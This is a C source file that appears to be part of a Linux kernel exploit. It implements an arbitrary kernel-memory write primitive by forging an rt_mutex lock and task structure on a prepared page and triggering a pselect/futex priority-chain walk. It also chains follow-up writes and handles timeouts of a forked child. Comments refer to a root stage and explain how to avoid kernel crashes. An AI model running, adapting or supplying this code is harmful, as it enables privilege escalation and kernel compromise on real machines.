#include "common.h"

#define DIRECT_WRITE_TIMEOUT_SEC 180

static uint64_t monotonic_ms(void) {
  struct timespec ts;
  if (clock_gettime(CLOCK_MONOTONIC, &ts) != 0) {
    return 0;
  }
  return (uint64_t)ts.tv_sec * 1000ULL +
         (uint64_t)ts.tv_nsec / 1000000ULL;
}

static void kill_and_reap_group(pid_t child) {
  int saved_errno = errno;
  kill(-child, SIGKILL);
  kill(child, SIGKILL);
  /* A direct-write child may have a thread spinning inside the kernel
   * rt_mutex chain walk (SIGKILL is not handled there), so a blocking
   * waitpid would hang this process forever.  Reap what can be reaped,
   * bounded, then move on. */
  uint64_t deadline = monotonic_ms() + 2000;
  for (;;) {
    pid_t got = waitpid(child, NULL, WNOHANG);
    if (got == child || (got < 0 && errno == ECHILD)) {
      break;
    }
    if (got < 0 && errno == EINTR) {
      continue;
    }
    if (monotonic_ms() >= deadline) {
      break;
    }
    usleep(10000);
  }
  errno = saved_errno;
}

static int direct_pselect_write_once_internal(
    uintptr_t target, uintptr_t value, int shape, int idx,
    uintptr_t followup_target, int followup_idx) {
  if (shape < 0 || shape > 1) {
    errno = EINVAL;
    return 0;
  }

  pid_t expected_parent = getpid();
  pid_t child = fork();
  if (child < 0) {
    pr_warning("direct-w64[%d] fork failed errno=%d\n", idx, errno);
    return 0;
  }

  if (child == 0) {
    if (setpgid(0, 0) != 0) {
      _exit(10);
    }
    if (prctl(PR_SET_PDEATHSIG, SIGKILL) != 0 ||
        getppid() != expected_parent) {
      _exit(11);
    }

    /* The payload page was prepared once by run_direct_root_stage() and is
     * inherited via fork.  Per-write KernelSnitch (hundreds of clone_child
     * forks + 4096 futex threads) made the whole system freeze after a few
     * reads, so only the page write is done here. */
    if (!page_base || !fake_task) {
      _exit(12);
    }
    set_pselect_write(target, value, shape);

    /* A fresh, never-used fake_lock slot per write: the chain walk leaves
     * a waiter-tree entry (pointer to the waiter thread's kernel stack) in
     * the lock, and that stack is freed when the child exits.  Reusing a
     * slot makes the next walk's prerequeue_top_waiter dereference a freed
     * stack (crash at rt_mutex_adjust_prio_chain+0x148: ldr [rb_leftmost+0x38]).
     * Slots: skb stream offset 0x6000 + k*0x100, k = 0..46
     * (data_len 0x8000 → usable stream up to 0x8e80, slot uses 0x20). */
    if (idx < 0 || idx > 46) {
      pr_warning("direct-w64[%d] lock-slot index out of range\n", idx);
      _exit(13);
    }
    fake_lock = page_base + SKB_DATA_DELTA + 0x6000 + (uintptr_t)idx * 0x100;

    pr_success("direct-w64[%d] target=%016zx value=%016zx shape=%d "
               "workspace=%016zx lock=%016zx\n",
               idx, target, value, shape, page_base, fake_lock);
    run_main_route_threads();

    int triggered = atomic_load(&route_done) &&
                    atomic_load(&consumer_calls) > 0 &&
                    atomic_load(&consumer_success) > 0;
    if (triggered && followup_target) {
      uintptr_t followup_value = page_base + 0x100;
      if ((followup_value & 0xff) != 0 ||
          ((followup_value >> 8) & 0xff) == 0 ||
          !is_direct_ptr(followup_value)) {
        _exit(14);
      }

      int followup_ok = 0;
      for (int attempt = 0; attempt < 3; attempt++) {
        if (direct_pselect_write_once(
                followup_target, followup_value, 1,
                followup_idx + attempt)) {
          followup_ok = 1;
          break;
        }
      }
      _exit(followup_ok ? 0 : 15);
    }
    _exit(triggered ? 0 : 16);
  }

  if (setpgid(child, child) != 0 && errno != EACCES && errno != ESRCH) {
    pr_warning("direct-w64[%d] parent setpgid failed child=%d errno=%d\n",
               idx, child, errno);
  }

  uint64_t deadline =
      monotonic_ms() + (uint64_t)DIRECT_WRITE_TIMEOUT_SEC * 1000ULL;
  int status = 0;
  for (;;) {
    pid_t got = waitpid(child, &status, WNOHANG);
    if (got == child) {
      break;
    }
    if (got < 0) {
      if (errno == EINTR) {
        continue;
      }
      kill_and_reap_group(child);
      return 0;
    }
    if (monotonic_ms() >= deadline) {
      pr_warning("direct-w64[%d] timeout child=%d seconds=%d\n",
                 idx, child, DIRECT_WRITE_TIMEOUT_SEC);
      kill_and_reap_group(child);
      errno = ETIMEDOUT;
      return 0;
    }
    usleep(10000);
  }

  if (!WIFEXITED(status) || WEXITSTATUS(status) != 0) {
    pr_warning("direct-w64[%d] child=%d status=0x%x\n", idx, child, status);
    return 0;
  }
  return 1;
}

int direct_pselect_write_once(
    uintptr_t target, uintptr_t value, int shape, int idx) {
  return direct_pselect_write_once_internal(
      target, value, shape, idx, 0, 0);
}

int direct_pselect_write_followup_once(
    uintptr_t target, uintptr_t value, int shape, int idx,
    uintptr_t followup_target, int followup_idx) {
  return direct_pselect_write_once_internal(
      target, value, shape, idx, followup_target, followup_idx);
}
